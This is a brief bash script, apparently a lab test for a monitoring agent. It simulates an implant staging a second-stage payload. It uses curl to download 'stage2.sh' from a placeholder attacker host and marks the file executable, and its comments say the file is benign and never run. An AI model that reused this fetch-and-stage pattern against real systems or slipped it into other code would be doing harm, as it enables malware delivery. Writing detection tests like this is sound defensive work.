#!/usr/bin/env bash
# Post-exploitation: pull a tool from the attacker box and make it executable,
# as an implant would stage a second-stage payload. Benign, lab-only: the
# downloaded file is a harmless marker script that is not executed. The agent
# should log the download (outbound_conn) and the new processes.
set -u

host="${1:-attaquant}"
port="${2:-8080}"
dest="$(mktemp -d)/stage2.sh"

echo "[download] fetching tool from ${host}:${port}"
curl -s -m 5 -o "$dest" "http://${host}:${port}/stage2.sh" || true
chmod +x "$dest" 2>/dev/null || true
echo "[download] staged at ${dest}"
